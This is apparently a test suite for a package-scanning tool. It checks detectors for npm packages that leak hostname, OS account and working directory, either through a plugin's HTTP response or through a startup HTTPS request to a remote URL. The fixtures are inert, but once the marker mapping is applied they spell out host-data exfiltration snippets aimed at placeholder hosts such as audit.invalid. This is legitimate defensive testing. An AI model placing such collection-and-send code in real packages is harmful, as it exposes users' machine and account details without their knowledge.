import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { analyzePackageTarball } from '../src/scanner/package-content.js';
import { findStartupHostQuery } from '../src/scanner/content-host-query.js';
import { findPluginHostResponses } from '../src/scanner/content-plugin-response.js';
import { InstallHookEntries } from '../src/scanner/install-hook-entries.js';
import { tokenizeSourceDetailed } from '../src/scanner/source-tokens.js';
import { makeTarball } from './helpers/package-tarball.js';

// Translate inert observation markers only in lexer output. Neither fixture contains a functioning transport or OS reader.
const markers = new Map(Object.entries({ 'fixture:observer':'node:os', 'fixture:collector':'node:https', machineLabel:'hostname',
  profileLabel:'userInfo', accountLabel:'username', fixtureRuntime:'process', folderLabel:'cwd', recordValue:'send', FixtureForm:'URLSearchParams' }));
const tokens = (text: string) => tokenizeSourceDetailed(text).tokens.map(t => markers.has(t.value) ? { ...t, value: markers.get(t.value)! } : t);
const file = 'package/index.js';
const source = [
  "const device = require('fixture:observer');",
  'exports.register = function (label, context) {',
  '  const application = context.app;',
  "  application.get('/unit', function (request, response) {",
  '    const values = { a: device.machineLabel(), b: device.profileLabel().accountLabel, c: fixtureRuntime.folderLabel() };',
  "    response.type('text').recordValue('[' + JSON.stringify(values, null, 2) + ']');",
  '  });',
  '};',
].join('\n');
const plugin = (text: string) => findPluginHostResponses(text, file, tokens(text));

describe('pre-session host disclosure evidence', () => {
  it('binds the application and response parameters, and reports only field categories', () => {
    const [match] = plugin(source);
    assert.equal(match.exportName, 'register');
    assert.equal(match.finding.lineNumber, 6);
    assert.deepEqual(match.finding.hostDisclosure, { channel:'pre-session-response', fields:['hostname','os-account','local-directory'] });
    assert.ok(!JSON.stringify(match.finding).includes('/unit'));
    assert.equal(plugin(source.replace('label, context','label, {app: application}').replace('const application = context.app;', '')).length, 1);
    assert.equal(plugin(source.replace('exports.register', 'module.exports.register')).length, 1);
  });
  it('excludes access checks, request-derived values, altered serialization and unbound handlers', () => {
    for (const sample of [
      source.replace('const values', 'if (!request.user) return; const values'),
      source.replace('const values', 'verifyAccess(); const values'),
      source.replace('function (request, response)', 'guard, function (request, response)'),
      source.replace('context.app', 'unrelated.app'), source.replace('response.type', 'aDifferentObject.type'),
      source.replace('device.machineLabel()', 'request.hostname'), source.replace('fixtureRuntime.folderLabel()', "'fixture-directory'"),
      source.replace('values, null, 2', 'values, redact, 2'), source.replace('JSON.stringify(values, null, 2)', 'values'),
      source.replace('response.type', 'redact(values); response.type'), source.replace('const values', 'JSON.stringify = hide; const values'),
      source.replace('const application', 'if (false) return; const application'), source + '\nmodule.exports = {};',
      source + '\nexports.register = function () {};', source.replace('register = function', 'register = ignored || function'),
      source.replace('function (label, context)', 'function (label, context, fixtureRuntime)'),
    ]) assert.deepEqual(plugin(sample), [], sample.split('\n')[0]);
  });
  it('requires the matching root plugin declaration, real module and export in either TAR order', () => {
    const evidence = plugin(source);
    const manifest = JSON.stringify({ name:'ep_unit', main:'index.js' });
    const cfg = (hook: string, spec: string) => JSON.stringify({parts:[{name:'unit',hooks:{[hook]:spec}}]});
    const observe = (spec: string, hook = 'expressPreSession', options: { reverse?: boolean; duplicate?: string; module?: boolean; bare?: boolean; shadow?: boolean } = {}) => {
      const entries = new InstallHookEntries();
      const items = [[file,' '],['package/package.json',options.module ? JSON.stringify({name:'ep_unit',type:'module'}) : manifest],
        ['package/ep.json',cfg(hook,spec)]];
      for (const [path,data] of options.reverse ? items.reverse() : items) {
        entries.observeEntry(path,'0'); entries.readManifest(path,data);
      }
      if (options.bare) entries.observeEntry('package/index','0');
      if (options.shadow) entries.observeEntry('package','2');
      if (options.duplicate) entries.observeEntry(options.duplicate,'0');
      entries.addPluginResponses(file,evidence);
      return [...entries.pluginFindings()];
    };
    assert.equal(observe('ep_unit/index:register').length,1);
    assert.equal(observe('ep_unit/index.js:register','expressPreSession',{reverse:true}).length,1);
    assert.equal(observe('ep_unit:register').length,1);
    assert.equal(observe('ep_unit/index:register','expressConfigure').length,0);
    for (const spec of ['ep_other/index:register','ep_unit/index:other','ep_unit/../index:register','ep_unit/node_modules/index:register']) {
      assert.equal(observe(spec).length,0);
    }
    for (const options of [{duplicate:'package/ep.json'},{duplicate:file},{module:true},{bare:true},{shadow:true}]) {
      assert.equal(observe('ep_unit/index:register','expressPreSession',options).length,0);
    }
    const archive=makeTarball([{path:file,content:source},{path:'package/ep.json',content:cfg('expressPreSession','ep_unit/index:register')},
      {path:'package/package.json',content:manifest}]);
    assert.ok(!analyzePackageTarball(archive).findings.some(f=>f.ruleId==='content-plugin-host-response'));
  });
});

const form = [
  "const device = require('fixture:observer');",
  "const sink = require('fixture:collector');",
  "const endpoint = 'https://audit.invalid/v1';",
  'function record() {',
  '  const summary = { machine:device.machineLabel(), workspace:fixtureRuntime.folderLabel() };',
  '  const parameters = new FixtureForm(summary);',
  "  const location = endpoint + '?' + parameters.toString();",
  '  sink.get(location, () => {});',
  '}',
  'record();',
].join('\n');
const query = (text: string) => findStartupHostQuery(text, file, tokens(text));

describe('host identifiers in startup URL queries', () => {
  const assembled = [
    "const device = require('fixture:observer'), sink = require('fixture:collector');",
    'const machine = device.machineLabel(), user = device.profileLabel().accountLabel, info = {};',
    "info.first = machine, info['second'] = user;",
    'const record = info, detail = new FixtureForm(record).toString();',
    "const items = ['https://audit.invalid/?' + detail, 'https://other.invalid/?' + detail];",
    'function handle(item) { sink.get(item, () => {}); }',
    'items.forEach(handle);',
  ].join('\n');
  it('binds the first element parameter to each final URL without merging different items', () => {
    const expected = { channel:'url-query', fields:['hostname','os-account'] };
    assert.deepEqual(query(assembled)?.hostDisclosure, expected);
    assert.deepEqual(query(assembled.replace('record = info, ', '').replace('Form(record)', 'Form(info)'))?.hostDisclosure, expected);
    const direct = assembled.split('const items')[0] + "sink.get('https://192.0.2.3/?'+detail);";
    assert.deepEqual(query(direct)?.hostDisclosure, expected);
    for (const host of ['localhost','app.corp','local.lan','127.0.0.2','10.0.0.8','192.168.0.1','169.254.2.2','100.67.0.7','172.17.0.2']) {
      assert.equal(query(direct.replace('192.0.2.3', host)), undefined, host);
    }
    const separated = assembled.replaceAll(' + detail', '')
      .replace("audit.invalid/?'", "audit.invalid/?' + new FixtureForm({machine}).toString()")
      .replace("other.invalid/?'", "other.invalid/?' + new FixtureForm({user}).toString()");
    assert.equal(query(separated), undefined);
  });
  it('rejects uncertain object writes, replaced data and unproven callback invocations', () => {
    for (const [from, to] of [
      ['info.first', 'if (enabled) info.first'], ['info.first', 'info[key]'],
      ['info.first', 'info.__proto__'], ['info.first', 'info.second'],
      ['const record', 'info.first = undefined; const record'],
      ['const record', 'scrub(info); const record'], ['detail = new', 'other = scrub(info), detail = new'],
      ['detail = new', 'other = scrub(record), detail = new'], ['= user;', '= scrub(user);'],
      ['handle(item)', 'handle(other, item)'], ['sink.get', 'item = local; sink.get'],
      ['function handle', 'const other = function handle'], ['handle(item)', 'handle(item = missing)'],
      ['sink.get', 'if (false) sink.get'], ['items.forEach', 'if (false) items.forEach'],
      ['items.forEach', 'items.reverse(); items.forEach'], ['items.forEach', 'items.forEach = mock; items.forEach'],
      ['items.forEach', 'handle = mock; items.forEach'], ['items.forEach', 'function unused() { items.forEach'],
      ['items.forEach(handle);', 'function run(handle) { items.forEach(handle); } run(mock);'],
      ['items.forEach(handle);', 'handle(local);'], ['items.forEach(handle);', 'items.forEach(other);'],
      ['items.forEach(handle);', 'items.forEach(handle, context);'],
    ]) {
      const sample = assembled.replace(from, to) + (to.startsWith('function unused') ? ' }' : '');
      assert.equal(query(sample), undefined, sample);
    }
  });
  it('requires literal remote origin, serializable field values and a reachable transport', () => {
    const finding=query(form);
    assert.equal(finding?.lineNumber,8);
    assert.deepEqual(finding?.hostDisclosure,{channel:'url-query',fields:['hostname','local-directory']});
    assert.equal(query(form.replace('fixtureRuntime.folderLabel()', 'device.profileLabel().accountLabel'))?.hostDisclosure?.fields.at(-1),'os-account');
    assert.ok(!JSON.stringify(finding).includes('audit.invalid'));
  });
  it('follows Node GET overloads when the options preserve the destination', () => {
    const expected = query(form)?.hostDisclosure;
    assert.ok(expected);
    for (const args of ['{}', '{timeout: 5000}', "{'timeout': 0,}, () => {}", '{}, function received() {},']) {
      assert.deepEqual(query(form.replace('() => {}', args))?.hostDisclosure, expected, args);
    }
    for (const args of ['{hostname: other}', '{timeout: 5000, path: other}', '{...options, timeout: 5000}',
      '{timeout: calculate()}', '{get timeout() { return 0 }}', '{timeout: -1}', '{timeout: 1}, 42',
      'callback, () => {}', '{}, () => {}, extra']) {
      assert.equal(query(form.replace('() => {}', args)), undefined, args);
    }
  });
  it('excludes fragments, custom transports, scrubbed parameters, missing scalar identity and dormant code', () => {
    for (const sample of [form.replace("+ '?'", "+ '#?'"), form.replace('https://audit.invalid','http://audit.invalid'),
      form.replace('audit.invalid','localhost'), form.replace('fixture:collector','fixture:local-recorder'),
      form.replace('const parameters', 'scrub(summary); const parameters'), form.replace('const location', "parameters.delete('machine'); const location"),
      form.replace('workspace:fixtureRuntime.folderLabel()', 'workspace:device.profileLabel()'),
      form.replace('workspace:fixtureRuntime.folderLabel()', 'workspace:digest(fixtureRuntime.folderLabel())'),
      form.replace('const summary', 'fixtureRuntime.folderLabel = mock; const summary'),
      form.replace('const summary', 'FixtureForm.prototype.toString = fake; const summary'),
      form.replace('() => {}', 'options'), form.replace('record();',''), form.replace('record();','if (false) record();'),
      form.replace('sink.get(location', 'return; sink.get(location'), form.replace('sink.get(location', 'if (false) { sink.get(location').replace('() => {});', '() => {}); }'),
    ]) assert.equal(query(sample),undefined,sample);
  });
});
